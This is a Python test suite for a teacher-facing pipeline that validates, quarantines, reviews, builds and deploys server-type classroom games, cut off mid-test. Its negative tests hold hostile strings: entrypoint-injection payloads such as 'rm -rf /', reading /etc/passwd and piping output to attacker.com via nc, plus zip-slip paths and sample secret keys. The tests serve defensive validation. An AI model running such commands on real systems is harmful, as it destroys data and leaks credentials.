"""Comprehensive test suite for Phase 5: Secure Integration Pipeline for External Server-Type Games.

Covers:
1. Static game submission regression test (unaffected, zero regression).
2. Strict server manifest validation (allowed engines, port range, entrypoint command whitelist, lockfile, resources).
3. Entrypoint command injection defense (metacharacters, pipes, subshells blocked).
4. Archive static inspection & quarantine:
   - Zip-Slip path traversal defense
   - Symlink rejection
   - Prohibited binary file rejection (.exe, .so, .dll, .bin, .sh, etc.)
   - Sensitive file rejection (.env, id_rsa, .key, .pem)
   - Secret leak scanning (OpenAI sk-, AWS AKIA, Google Service Account keys)
   - Zip bomb / excessive expansion ratio caps (>10x, >100MB, >500 files)
5. Full 7-stage lifecycle state machine:
   제출(submitted) -> 격리·정적 검사(quarantined) -> 독립 검토(pending_review)
   -> 제한된 빌드(pending_build -> built) -> 불변 버전 승인(approved)
   -> 운영자 배포(deployed) -> 교사별 설치·업데이트·복원(installed / rollback)
6. Security invariants:
   - Submitter self-review and self-approval denied.
   - Default empty reviewer list blocks review.
   - Builder isolation unverified blocks build and maintains quarantine.
   - Disabled-by-default execution blocks deployment and session issuance.
   - Fail-closed session secret key (no hardcoded insecure fallback).
   - Class authorization & installed game active verification for session tickets.
   - Short-lived HMAC session tickets with scope-limited binding (denies cross-class/cross-game).
   - Version backup and rollback.
   - Revocation workflow.
7. Declarative backup scope and Cloud Run isolation template verification (IAM-only invocation, Direct VPC egress, unprivileged SA).
8. HTTP Route Dispatch & Origin Verification.
"""
from __future__ import annotations

import base64
import copy
import hashlib
import io
import json
import os
from pathlib import Path
import stat
import tarfile
import time
import unittest
from unittest.mock import patch
import uuid
import zipfile
from typing import Any, Dict, List, Optional

from cloud.backup_scope import KNOWN_COLLECTIONS, COLLECTION_RULES, STORAGE_PREFIXES, validate_coverage
from cloud.game_service import GameService
from cloud.identity import IdentityError
from cloud.server_game_package import (
    deploy_timeout_seconds,
    ALLOWED_ENGINES,
    ALLOWED_SERVER_ENGINES,
    MAX_ENTRYPOINT_TOKENS,
    MAX_PACKAGE_FILES,
    MAX_PACKAGE_SIZE_BYTES,
    MAX_UNPACKED_SIZE_BYTES,
    MAX_ZIP_BOMB_RATIO,
    inspect_server_package,
    normalize_server_manifest,
    validate_server_manifest,
)
from cloud.server_game_routes import dispatch_server_game_route
from cloud.server_game_service import (
    BUILD_ISOLATION_ENV_VAR,
    ENABLED_ENV_VAR,
    REVIEWER_ENV_VAR,
    RUNTIME_NETWORK_ENV_VAR,
    RUNTIME_NETWORK_ISOLATION_ENV_VAR,
    RUNTIME_SUBNET_ENV_VAR,
    SESSION_SECRET_ENV_VAR,
    SUBMISSION_COLLECTION,
    MODULES_COLLECTION,
    BACKUP_COLLECTION,
    AUDIT_COLLECTION,
    _install_id,
    render_server_game_template,
    ServerGameService,
)
from cloud.server_game_cloud import runtime_template_matches, v2_service


# ==============================================================================
# In-Memory Synthetic Mocks (Firestore & GCS)
# ==============================================================================

class MockDocSnap:
    def __init__(self, doc_id: str, data: Optional[Dict[str, Any]], ref: Optional[MockDoc] = None):
        self.id = doc_id
        self._data = copy.deepcopy(data) if data is not None else None
        self.exists = data is not None
        self.reference = ref

    def to_dict(self) -> Optional[Dict[str, Any]]:
        return copy.deepcopy(self._data) if self.exists else None


class MockDoc:
    def __init__(self, collection: MockCollection, doc_id: str):
        self.collection = collection
        self.id = str(doc_id)

    def get(self, transaction: Any = None) -> MockDocSnap:
        data = self.collection.rows.get(self.id)
        return MockDocSnap(self.id, data, ref=self)

    def set(self, data: Dict[str, Any], merge: bool = False) -> None:
        if merge and self.id in self.collection.rows:
            self.collection.rows[self.id].update(copy.deepcopy(data))
        else:
            self.collection.rows[self.id] = copy.deepcopy(data)

    def update(self, data: Dict[str, Any]) -> None:
        if self.id not in self.collection.rows:
            raise KeyError(f"Document {self.id} not found")
        self.collection.rows[self.id].update(copy.deepcopy(data))

    def create(self, data: Dict[str, Any]) -> None:
        if self.id in self.collection.rows:
            raise AssertionError(f"Duplicate create for {self.id}")
        self.set(data)

    def delete(self) -> None:
        self.collection.rows.pop(self.id, None)


class MockQuery:
    def __init__(self, collection: MockCollection, filters: tuple = ()):
        self.collection = collection
        self.filters = list(filters)
        self._limit_count: Optional[int] = None

    def where(self, field: str, op: str, value: Any) -> MockQuery:
        return MockQuery(self.collection, tuple([*self.filters, (field, op, value)]))

    def limit(self, count: int) -> MockQuery:
        q = MockQuery(self.collection, tuple(self.filters))
        q._limit_count = count
        return q

    def stream(self):
        count = 0
        for doc_id, data in list(self.collection.rows.items()):
            match = True
            for field, op, value in self.filters:
                if op == "==" and data.get(field) != value:
                    match = False
                    break
                elif op == "in" and data.get(field) not in value:
                    match = False
                    break
            if match:
                yield MockDocSnap(doc_id, data, ref=self.collection.document(doc_id))
                count += 1
                if self._limit_count and count >= self._limit_count:
                    break


class MockCollection:
    def __init__(self):
        self.rows: Dict[str, Dict[str, Any]] = {}

    def document(self, doc_id: Optional[str] = None) -> MockDoc:
        if doc_id is None:
            doc_id = uuid.uuid4().hex
        return MockDoc(self, doc_id)

    def where(self, field: str, op: str, value: Any) -> MockQuery:
        return MockQuery(self).where(field, op, value)

    def stream(self):
        return MockQuery(self).stream()


class MockDatabase:
    def __init__(self):
        self.collections: Dict[str, MockCollection] = {}

    def collection(self, name: str) -> MockCollection:
        return self.collections.setdefault(name, MockCollection())


class MockBlob:
    def __init__(self, name: str, bucket: MockBucket):
        self.name = name
        self.bucket = bucket
        self.generation = 2 if name in bucket.files else 1

    def upload_from_string(self, data: Any, content_type: Optional[str] = None, if_generation_match: Optional[int] = None) -> None:
        if if_generation_match == 0 and self.name in self.bucket.files:
            raise AssertionError("object already exists")
        raw = bytes(data) if isinstance(data, (bytes, bytearray)) else str(data).encode("utf-8")
        self.bucket.files[self.name] = (raw, content_type)
        self.bucket.upload_history[self.name] = (raw, content_type)
        self.generation += 1

    def download_as_bytes(self, if_generation_match=None) -> bytes:
        if if_generation_match is not None:
            assert if_generation_match == self.generation
        if self.name not in self.bucket.files:
            raise KeyError(self.name)
        return self.bucket.files[self.name][0]

    def exists(self) -> bool:
        return self.name in self.bucket.files

    def reload(self) -> None:
        pass

    def delete(self, if_generation_match=None) -> None:
        if if_generation_match is not None and if_generation_match != self.generation:
            raise AssertionError("generation mismatch")
        self.bucket.files.pop(self.name, None)


class MockBucket:
    def __init__(self, name: str = "schoolclassscorecheck.appspot.com"):
        self.name = name
        self.files: Dict[str, tuple[bytes, Optional[str]]] = {}
        self.upload_history: Dict[str, tuple[bytes, Optional[str]]] = {}

    def blob(self, name: str) -> MockBlob:
        return MockBlob(name, self)


class MockCloudClient:
    def __init__(self):
        self.requests: List[Dict[str, Any]] = []
        self.waits: List[Dict[str, Any]] = []
        self.services = {}
        self.build_status = "SUCCESS"
        # Statuses handed out one per GET builds/<id>; the last one repeats. Empty: use build_status.
        self.build_sequence: List[str] = []
        self.build_specs: Dict[str, Any] = {}
        self.omit_build_id = False
        self.missing_digest = False
        self.wait_error = None
        # Result of GET /v2/.../operations/...; None means {"done": True}.
        self.run_operation: Optional[Dict[str, Any]] = None

    def build_gets(self) -> List[Dict[str, Any]]:
        return [r for r in self.requests if r["host"] == "cloudbuild.googleapis.com" and r["method"] == "GET"]

    def build_posts(self) -> List[Dict[str, Any]]:
        return [r for r in self.requests if r["host"] == "cloudbuild.googleapis.com" and r["method"] == "POST"]

    def request(self, host: str, path: str, method: str = "GET", payload: Any = None) -> Dict[str, Any]:
        self.requests.append({"host": host, "path": path, "method": method, "payload": payload})
        if host == "cloudbuild.googleapis.com":
            if method == "POST":
                build_id = str(uuid.uuid4())
                self.build_specs[build_id] = payload
                metadata = {} if self.omit_build_id else {"build": {"id": build_id}}
                return {"name": "operations/build/schoolclassscorecheck/" + build_id, "done": False, "metadata": metadata}
            build_id = path.rsplit("/builds/", 1)[1]
            status = (self.build_sequence.pop(0) if len(self.build_sequence) > 1
                      else (self.build_sequence[0] if self.build_sequence else self.build_status))
            image = self.build_specs[build_id]["images"][0]
            return {
                "id": build_id,
                "status": status,
                "results": {
                    "images": [] if self.missing_digest else [
                        {
                            "name": image,
                            "digest": "sha256:" + hashlib.sha256(image.encode()).hexdigest(),
                        }
                    ]
                }
            }
        if host == "run.googleapis.com":
            if path.endswith(":getIamPolicy"):
                return {"etag": "synthetic-etag", "bindings": []}
            if path.endswith(":setIamPolicy"):
                return payload["policy"]
            if method == "POST":
                name = path.split("serviceId=")[1]
                base = path.split("/services?")[0] + "/services/" + name
                self.services[base] = {**copy.deepcopy(payload), "uri": f"https://{name}-synthetic.us-central1.run.app",
                    "terminalCondition": {"state": "CONDITION_SUCCEEDED"}, "latestReadyRevision": name + "-00001", "reconciling": False}
                return {"name": "projects/schoolclassscorecheck/locations/us-central1/operations/synthetic-run", "done": False}
            if "/operations/" in path:
                return copy.deepcopy(self.run_operation) if self.run_operation is not None else {"done": True}
            return copy.deepcopy(self.services[path])
        return {}

    def wait(self, host: str, operation_name: str, version="v1") -> Dict[str, Any]:
        # Regional Cloud Build operations cannot be polled through the global operations URL (404).
        assert host != "cloudbuild.googleapis.com", "Cloud Build must be read through builds/{id}, never wait()"
        self.waits.append({"host": host, "operation_name": operation_name, "version": version})
        if self.wait_error:
            raise self.wait_error
        return {}

    def optional(self, host: str, path: str) -> Optional[Dict[str, Any]]:
        return copy.deepcopy(self.services.get(path))


class MockHttpHandler:
    def __init__(self, command="GET", path="/", headers=None, body=None, cookie="valid_session"):
        self.command = command
        self.path = path
        self.headers = headers or {}
        self.body = body
        self._cookie = cookie
        self.sent_status = None
        self.sent_json = None
        self.sent_headers: Dict[str, str] = {}
        self.wfile = io.BytesIO()

    def cookie_value(self):
        return self._cookie

    def read_json(self, max_bytes=64 * 1024):
        return self.body

    def send_json(self, status, payload):
        self.sent_status = status
        self.sent_json = payload

    def send_response(self, code: int):
        self.sent_status = code

    def send_header(self, key: str, value: str):
        self.sent_headers[key] = value

    def end_headers(self):
        pass

    def identity_error(self, err):
        self.sent_status = getattr(err, "status", 500)
        self.sent_json = {"error": str(err), "code": getattr(err, "code", "UNKNOWN_ERROR")}


# ==============================================================================
# Helper archive builder
# ==============================================================================

def make_zip(files: Dict[str, Any]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in files.items():
            if isinstance(content, str):
                data = content.encode("utf-8")
            elif isinstance(content, (bytes, bytearray)):
                data = bytes(content)
            else:
                data = json.dumps(content, ensure_ascii=False).encode("utf-8")
            zf.writestr(name, data)
    return buf.getvalue()


def valid_server_manifest(override: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    base = {
        "manifest_version": "1.0",
        "id": "quiz-battle-srv",
        "name": "퀴즈 배틀 서버",
        "version": "1.2.0",
        "category": "과학 퀴즈",
        "description": "실시간 과학 퀴즈 대전 서버",
        "author": "교사 연구회",
        "runtime": {
            "type": "server",
            "engine": "node:20",
            "entrypoint": "node server.js",
            "port": 3000,
            "health_path": "/healthz",
        },
        "lockfile": "package-lock.json",
        "endpoints": {
            "http": "/api",
            "websocket": "/ws",
        },
        "resources": {
            "cpu": "1.0",
            "memory": "512Mi",
            "max_concurrency": 80,
            "max_instances": 2,
            "timeout_seconds": 120,
        },
        "permissions": {
            "network_egress": "none",
            "storage_access": "read_only",
        },
    }
    if override:
        base.update(override)
    return base


def valid_server_package_files(manifest_override: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    manifest = valid_server_manifest(manifest_override)
    return {
        "manifest.json": manifest,
        "package.json": {
            "name": "quiz-battle-srv",
            "version": "1.2.0",
            "scripts": {"start": "node server.js"},
            "dependencies": {"ws": "^8.14.0"},
        },
        "package-lock.json": {
            "name": "quiz-battle-srv",
            "version": "1.2.0",
            "lockfileVersion": 3,
            "packages": {},
        },
        "server.js": "const http = require('http'); const server = http.createServer((req,res)=>{res.end('OK')}); server.listen(3000);",
    }


# ==============================================================================
# Pipeline Test Cases
# ==============================================================================

class ServerGamePipelineTests(unittest.TestCase):
    def setUp(self):
        self.env_patch = patch.dict(os.environ, {
            "THINKGROW_GCP_PROJECT": "schoolclassscorecheck",
            "THINKGROW_ENGINE_ORIGIN": "https://synthetic-gateway.us-central1.run.app",
            RUNTIME_NETWORK_ENV_VAR: "synthetic-untrusted-games",
            RUNTIME_SUBNET_ENV_VAR: "synthetic-us-central1-games",
            RUNTIME_NETWORK_ISOLATION_ENV_VAR: "1",
            "THINKGROW_SERVER_GAME_BUILD_POOL": "projects/schoolclassscorecheck/locations/us-central1/workerPools/synthetic-isolated",
            "THINKGROW_SERVER_GAME_BUILD_SA": "untrusted-game-build@schoolclassscorecheck.iam.gserviceaccount.com",
            "THINKGROW_SERVER_GAME_ARTIFACT_REPOSITORY": "us-central1-docker.pkg.dev/schoolclassscorecheck/untrusted-games",
            "THINKGROW_SERVER_GAME_NPM_REGISTRY": "https://us-central1-npm.pkg.dev/schoolclassscorecheck/server-game-npm/",
            "THINKGROW_SERVER_GAME_PYTHON_INDEX": "https://us-central1-python.pkg.dev/schoolclassscorecheck/server-game-python/simple/",
            "THINKGROW_SERVER_GAME_DOCKERFILE_FRONTEND_IMAGE": "us-central1-docker.pkg.dev/schoolclassscorecheck/server-game-base/docker/dockerfile@sha256:" + "f" * 64,
            "THINKGROW_SERVER_GAME_TOKEN_BUILDER_IMAGE": "us-central1-docker.pkg.dev/schoolclassscorecheck/server-game-tools/google.com/cloudsdktool/google-cloud-cli@sha256:" + "c" * 64,
            "THINKGROW_SERVER_GAME_DOCKER_BUILDER_IMAGE": "us-central1-docker.pkg.dev/schoolclassscorecheck/server-game-tools/cloud-builders/docker@sha256:" + "d" * 64,
            "THINKGROW_SERVER_GAME_BASE_IMAGES": json.dumps({
                "node:20": "us-central1-docker.pkg.dev/schoolclassscorecheck/server-game-base/library/node@sha256:" + "a" * 64,
                "python:3.12": "us-central1-docker.pkg.dev/schoolclassscorecheck/server-game-base/library/python@sha256:" + "b" * 64,
            }),
        })
        self.env_patch.start()
        self.addCleanup(self.env_patch.stop)
        self.db = MockDatabase()
        self.bucket = MockBucket()
        self.build_bucket = MockBucket("schoolclassscorecheck-server-game-build")
        self.session_secret = "test-synthetic-gateway-secret-32b"
        self.cloud_client = MockCloudClient()
        self.service = ServerGameService(self.db, self.bucket, build_bucket=self.build_bucket,
                                         session_secret=self.session_secret, cloud_client=self.cloud_client,
                                         runtime_token_provider=lambda audience: "synthetic-runtime-token")

        # Actors
        self.teacher_author = {"id": "teacher_kim", "uid": "teacher_kim_uid", "role": "teacher"}
        self.teacher_reviewer = {"id": "teacher_park", "uid": "teacher_park_uid", "role": "teacher"}
        self.student = {"id": "student_lee", "role": "student"}

        # Configure environment variables for test isolation
        os.environ[REVIEWER_ENV_VAR] = "teacher_park,teacher_park_uid"
        os.environ[ENABLED_ENV_VAR] = "1"

        os.environ[BUILD_ISOLATION_ENV_VAR] = "1"
        os.environ[SESSION_SECRET_ENV_VAR] = self.session_secret

        # Setup authorized class and membership in Firestore
        self.class_id = "class_science_5a"
        self.db.collection("classes").document(self.class_id).set({
            "id": self.class_id,
            "owner_id": self.teacher_author["id"],
            "active": True,
            "name": "5학년 과학",
        })
        self.db.collection("classMemberships").document(f"{self.class_id}__{self.student['id']}").set({
            "class_id": self.class_id,
            "student_id": self.student["id"],
            "active": True,
        })
        self.db.collection("classMemberships").document(f"{self.class_id}__student_01").set({
            "class_id": self.class_id,
            "student_id": "student_01",
            "active": True,
        })

        # Installed module in gameModules for class owner
        self.install_id = _install_id(self.teacher_author["id"], "quiz-battle-srv")
        self.db.collection(MODULES_COLLECTION).document(self.install_id).set({
            "id": self.install_id,
            "install_id": self.install_id,
            "source_module_id": "quiz-battle-srv",
            "owner_id": self.teacher_author["id"],
            "status": "installed",
            "version": "1.2.0",
            "runtime_type": "server",
        })
        self.fixture_image = "us-central1-docker.pkg.dev/schoolclassscorecheck/untrusted-games/synthetic@sha256:" + "a" * 64
        self.db.collection(SUBMISSION_COLLECTION).document("synthetic-release").set({
            "owner_id": self.teacher_author["id"], "status": "deployed",
            "approval": {"build_artifact_digest": self.fixture_image}})
        self.runtime_snapshot = {"runtime_type": "server", "owner_id": self.teacher_author["id"],
            "version": "1.2.0", "submission_id": "synthetic-release", "image_digest": self.fixture_image,
            "cloud_run_url": "https://synthetic-game.us-central1.run.app", "endpoints": {"student": "/index.html"}}
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).set({
            "class_id": self.class_id, "status": "running", "run_id": "synthetic-run", "room_code": "ROOM-123",
            "participants": {self.student["id"]: {}, "student_01": {}}, "runtime_snapshot": self.runtime_snapshot})

    def test_provisioning_script_withholds_project_wide_cloud_build_create_permission(self):
        script_path = Path(__file__).resolve().parents[1] / "scripts" / "provision_server_game_infra.ps1"
        script = script_path.read_text(encoding="utf-8")
        self.assertNotIn("cloudbuild.builds.create", script)
        self.assertNotIn("run.services.setIamPolicy", script)
        self.assertNotIn('Add-ServiceAccountBinding -ServiceAccount $operatorSA', script)
        self.assertIn('"storage.googleapis.com"', script)

    def tearDown(self):
        os.environ.pop(REVIEWER_ENV_VAR, None)
        os.environ.pop(ENABLED_ENV_VAR, None)
        os.environ.pop(BUILD_ISOLATION_ENV_VAR, None)
        os.environ.pop(SESSION_SECRET_ENV_VAR, None)

    # --------------------------------------------------------------------------
    # 1. Static Game Submission Regression
    # --------------------------------------------------------------------------
    def test_static_game_submission_regression_unaffected(self):
        """Static HTML/JS game submissions must continue to work with zero regression."""
        static_manifest = {"id": "static-flashcard", "name": "단어 카드", "version": "1.0.0", "runtime": {"type": "static"}}
        static_files = {
            "manifest.json": json.dumps(static_manifest),
            "index.html": "<!DOCTYPE html><html><body><h1>Cards</h1></body></html>",
        }
        static_zip = make_zip(static_files)

        # Static package inspection via GameService
        game_svc = GameService.__new__(GameService)
        inspected = game_svc.inspect_package(static_zip)
        self.assertTrue(inspected["valid"])
        self.assertEqual(inspected["manifest"]["id"], "static-flashcard")

    # --------------------------------------------------------------------------
    # 2. Manifest Validation & Allowed Engines
    # --------------------------------------------------------------------------
    def test_valid_server_manifest_passes_validation(self):
        manifest = valid_server_manifest()
        valid, reasons, warnings = validate_server_manifest(manifest)
        self.assertTrue(valid, f"Validation failed with: {reasons}")
        self.assertEqual(reasons, [])

    def test_server_manifest_missing_or_unsupported_engine(self):
        # Missing runtime
        manifest = valid_server_manifest()
        del manifest["runtime"]
        valid, reasons, _ = validate_server_manifest(manifest)
        self.assertFalse(valid)
        self.assertTrue(any("runtime" in r for r in reasons))

        # Unsupported engine
        for bad_engine in ("node:14", "ruby:3.0", "java:17", "php:8.2"):
            with self.subTest(engine=bad_engine):
                bad_manifest = valid_server_manifest({"runtime": {
                    "type": "server",
                    "engine": bad_engine,
                    "entrypoint": "start.sh",
                    "port": 3000,
                }})
                valid, reasons, _ = validate_server_manifest(bad_manifest)
                self.assertFalse(valid)
                self.assertTrue(any("지원되지 않는 런타임 엔진" in r for r in reasons))

        # Allowed engines
        for ok_engine in ALLOWED_ENGINES:
            with self.subTest(engine=ok_engine):
                ok_manifest = valid_server_manifest({
                    "runtime": {
                        "type": "server",
                        "engine": ok_engine,
                        "entrypoint": "node server.js" if "node" in ok_engine else "python app.py",
                        "port": 3000,
                    },
                    "lockfile": "package-lock.json" if "node" in ok_engine else "requirements.txt",
                })
                valid, reasons, _ = validate_server_manifest(ok_manifest)
                self.assertTrue(valid, f"Engine {ok_engine} should be allowed: {reasons}")

    def test_server_manifest_missing_lockfile_rejected(self):
        manifest = valid_server_manifest()
        del manifest["lockfile"]
        valid, reasons, _ = validate_server_manifest(manifest)
        self.assertFalse(valid)
        self.assertTrue(any("lockfile" in r for r in reasons))

    def test_server_manifest_port_range_and_resource_caps(self):
        # Privileged ports rejected
        for bad_port in (80, 443, 22, 1023, 70000, "not-a-port"):
            with self.subTest(port=bad_port):
                manifest = valid_server_manifest({"runtime": {
                    "type": "server", "engine": "node:20", "entrypoint": "node server.js", "port": bad_port
                }})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("포트" in r for r in reasons))

        # CPU limits: invalid values rejected safely without exceptions
        for bad_cpu in ("2.0", "5", "0", "-1", "invalid-cpu", "0.5", "500m", "nan", "inf"):
            with self.subTest(cpu=bad_cpu):
                manifest = valid_server_manifest({"resources": {"cpu": bad_cpu}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("CPU" in r for r in reasons))

        # CPU limits: valid values accepted
        for ok_cpu in ("1.0", "1", "1000m"):
            with self.subTest(cpu=ok_cpu):
                manifest = valid_server_manifest({"resources": {"cpu": ok_cpu}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertTrue(valid, f"Valid CPU {ok_cpu} should pass: {reasons}")

        # Memory limits: invalid values rejected safely
        for bad_mem in ("2Gi", "4Gi", "-512Mi", "0Mi", "invalid-mem", "128Mi", "256M"):
            with self.subTest(memory=bad_mem):
                manifest = valid_server_manifest({"resources": {"memory": bad_mem}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("메모리" in r for r in reasons))

        # Memory limits: valid values accepted
        for ok_mem in ("512Mi", "1024Mi", "1Gi", "1G"):
            with self.subTest(memory=ok_mem):
                manifest = valid_server_manifest({"resources": {"memory": ok_mem}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertTrue(valid, f"Valid memory {ok_mem} should pass: {reasons}")

        # Timeout limits: invalid values rejected safely
        for bad_timeout in (600, 0, -10, "not-a-number"):
            with self.subTest(timeout=bad_timeout):
                manifest = valid_server_manifest({"resources": {"timeout_seconds": bad_timeout}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("타임아웃" in r for r in reasons))

        # Concurrency limits: invalid values rejected safely
        for bad_conc in (251, 0, -5, "not-a-number"):
            with self.subTest(concurrency=bad_conc):
                manifest = valid_server_manifest({"resources": {"max_concurrency": bad_conc}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("동시성" in r for r in reasons))

        # Instance limits: invalid values rejected safely
        for bad_inst in (10, 0, -1, "not-a-number"):
            with self.subTest(instances=bad_inst):
                manifest = valid_server_manifest({"resources": {"max_instances": bad_inst}})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid)
                self.assertTrue(any("인스턴스" in r for r in reasons))

    # --------------------------------------------------------------------------
    # 3. Entrypoint Command Injection Defense
    # --------------------------------------------------------------------------
    def test_entrypoint_command_injection_blocked(self):
        injection_payloads = [
            "node server.js; rm -rf /",
            "node server.js && cat /etc/passwd",
            "node server.js | nc attacker.com 4444",
            "node server.js > /var/log/app.log",
            "node $(whoami).js",
            "node `id`.js",
            "sh -c 'node server.js'",
            "node server.js & exit 1",
            "node server.js < /dev/urandom",
            "node server.js || echo failed",
        ]
        for injection in injection_payloads:
            with self.subTest(entrypoint=injection):
                manifest = valid_server_manifest({"runtime": {
                    "type": "server",
                    "engine": "node:20",
                    "entrypoint": injection,
                    "port": 3000,
                }})
                valid, reasons, _ = validate_server_manifest(manifest)
                self.assertFalse(valid, f"Expected entrypoint injection to be rejected: {injection}")
                self.assertTrue(any("메타문자" in r or "위험" in r or "명령" in r for r in reasons))

    # --------------------------------------------------------------------------
    # 4. Archive Static Inspection: Zip-Slip, Symlinks, Prohibited Files, Secrets
    # --------------------------------------------------------------------------
    def test_archive_inspection_valid_package(self):
        files = valid_server_package_files()
        archive_bytes = make_zip(files)
        res = inspect_server_package(archive_bytes)
        self.assertTrue(res["valid"])
        self.assertEqual(res["status"], "quarantined_verified")
        self.assertEqual(res["file_count"], 4)
        self.assertTrue(res["package_hash"])
        self.assertTrue(res["content_hash"])

    def test_archive_zip_slip_rejected(self):
        files = valid_server_package_files()
        files["../../outside.js"] = "console.log('escape');"
        archive_bytes = make_zip(files)
        with self.assertRaises(IdentityError) as ctx:
            inspect_server_package(archive_bytes)
        self.assertEqual(ctx.exception.code, "ZIP_SLIP_DETECTED")

    def test_archive_symlink_rejected(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("manifest.json", json.dumps(valid_server_manifest()))
            zf.writestr("package-lock.json", "{}")
            zf.writestr("server.js", "console.log('hi');")
            zi = zipfile.ZipInfo("symlink_target.js")
            zi.create_system = 3  # Unix
            zi.external_attr = (stat.S_IFLNK | 0o777) << 16
            zf.writestr(zi, "/etc/passwd")

        with self.assertRaises(IdentityError) as ctx:
            inspect_server_package(buf.getvalue())
        self.assertEqual(ctx.exception.code, "SYMLINK_REJECTED")

    def test_archive_prohibited_extensions_rejected(self):
        for bad_ext in (".exe", ".dll", ".so", ".bin", ".sh", ".bat", ".cmd"):
            with self.subTest(ext=bad_ext):
                files = valid_server_package_files()
                files[f"helper{bad_ext}"] = "binary data"
                res = inspect_server_package(make_zip(files))
                self.assertFalse(res["valid"])
                self.assertTrue(any(bad_ext in r for r in res["reasons"]))

    def test_archive_sensitive_filenames_rejected(self):
        for sensitive in (".env", ".env.local", "id_rsa", "server.key", "service-account.json"):
            with self.subTest(file=sensitive):
                files = valid_server_package_files()
                files[sensitive] = "KEY=SECRET"
                res = inspect_server_package(make_zip(files))
                self.assertFalse(res["valid"])
                self.assertTrue(any("민감 파일" in r for r in res["reasons"]))

    def test_archive_secret_scanning_in_text(self):
        leaks = [
            ("OpenAI Key", "sk-proj-abc1234567890abcdefghijklmnopqrstuvwxyz123456"),
            ("AWS Key", "AKIAIOSFODNN7EXAMPLE"),
            ("RSA Key", "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA0\n-----END RSA PRIVATE KEY-----"),
            ("Google Service Account", '{"type": "service_account", "private_key_id": "999"}'),
        ]
        for label, secret in leaks:
            with self.subTest(leak=label):
                files = valid_server_package_files()
                files["config.js"] = f"const apiKey = '{secret}';"
                res = inspect_server_package(make_zip(files))
                self.assertFalse(res["valid"])
                self.assertTrue(any("비밀키" in r or "유출" in r for r in res["reasons"]))

    def test_archive_zip_bomb_detection(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("manifest.json", json.dumps(valid_server_manifest()))
            zf.writestr("package-lock.json", "{}")
            zf.writestr("large_zeroes.dat", b"\0" * (12 * 1024 * 1024))

        with self.assertRaises(IdentityError) as ctx:
            inspect_server_package(buf.getvalue())
        self.assertEqual(ctx.exception.code, "ZIP_BOMB_DETECTED")

    # --------------------------------------------------------------------------
    # 5. Full 7-Stage State Machine Lifecycle
    # --------------------------------------------------------------------------
    def test_full_7_stage_lifecycle(self):
        """End-to-end flow: submit -> quarantine -> review -> build -> approve -> deploy -> install -> rollback."""
        files = valid_server_package_files()
        archive_bytes = make_zip(files)
        pkg_base64 = base64.b64encode(archive_bytes).decode("utf-8")

        # Stage 1: Submission -> Quarantine
        submit_payload = {
            "package_base64": pkg_base64,
            "privacy_confirmed": True,
        }
        sub_view = self.service.submit_server_game(self.teacher_author, submit_payload)
        submission_id = sub_view["id"]

        self.assertEqual(sub_view["status"], "pending_review")
        self.assertEqual(sub_view["quarantine_status"], "quarantined_verified")
        self.assertTrue(sub_view["storage_path"].startswith(f"server-game-quarantine/{submission_id}/"))

        # Check quarantine in bucket
        blob_path = sub_view["storage_path"]
        self.assertIn(blob_path, self.bucket.files)
        self.assertEqual(self.bucket.files[blob_path][0], archive_bytes)

        # Stage 2: Independent Review
        review_payload = {
            "decision": "approve_for_build",
            "notes": "정적 분석 결과 이상 없음. 빌드 승인합니다.",
        }
        review_view = self.service.review_submission(self.teacher_reviewer, submission_id, review_payload)
        self.assertEqual(review_view["status"], "pending_build")
        self.assertEqual(review_view["review"]["decision"], "approved_for_build")

        # Stage 3: Restricted Build
        started_view = self.service.build_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(started_view["status"], "building")
        build_view = self.service.check_build(self.teacher_reviewer, submission_id)
        self.assertEqual(build_view["status"], "built")
        self.assertTrue(build_view["build"]["success"])
        self.assertTrue(build_view["build"]["build_artifact_digest"].startswith("us-central1-docker.pkg.dev/"))

        # Stage 4: Immutable Version Approval
        approval_view = self.service.approve_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(approval_view["status"], "approved")
        approval = approval_view["approval"]
        self.assertEqual(approval["source_module_id"], "quiz-battle-srv")
        self.assertEqual(approval["version"], "1.2.0")
        self.assertTrue(approval["manifest_hash"])
        self.assertEqual(approval["build_artifact_digest"], build_view["build"]["build_artifact_digest"])

        # Stage 5: Operator Deployment
        self.assertEqual(self.service.deploy_submission(self.teacher_reviewer, submission_id)["status"], "deploying")
        deploy_view = self.service.check_deploy(self.teacher_reviewer, submission_id)
        self.assertEqual(deploy_view["status"], "deployed")
        deployment = deploy_view["deployment"]
        self.assertRegex(deployment["service_name"], r"^tg-game-quiz-battle-srv-[a-f0-9]{24}$")
        self.assertEqual(deployment["runtime_boundary"], "isolated-cloud-run")
        self.assertEqual(deployment["ingress"], "all-iam-restricted")
        self.assertEqual(deployment["vpc_access"]["egress"], "ALL_TRAFFIC")
        self.assertEqual(deployment["vpc_access"]["networkInterfaces"][0]["network"], "synthetic-untrusted-games")
        self.assertEqual(deployment["service_account"], "tg-game-runtime@schoolclassscorecheck.iam.gserviceaccount.com")
        iam_update = next(row for row in self.cloud_client.requests
                          if row["host"] == "run.googleapis.com" and row["path"].endswith(":setIamPolicy"))
        invoker = next(binding for binding in iam_update["payload"]["policy"]["bindings"]
                       if binding["role"] == "roles/run.invoker")
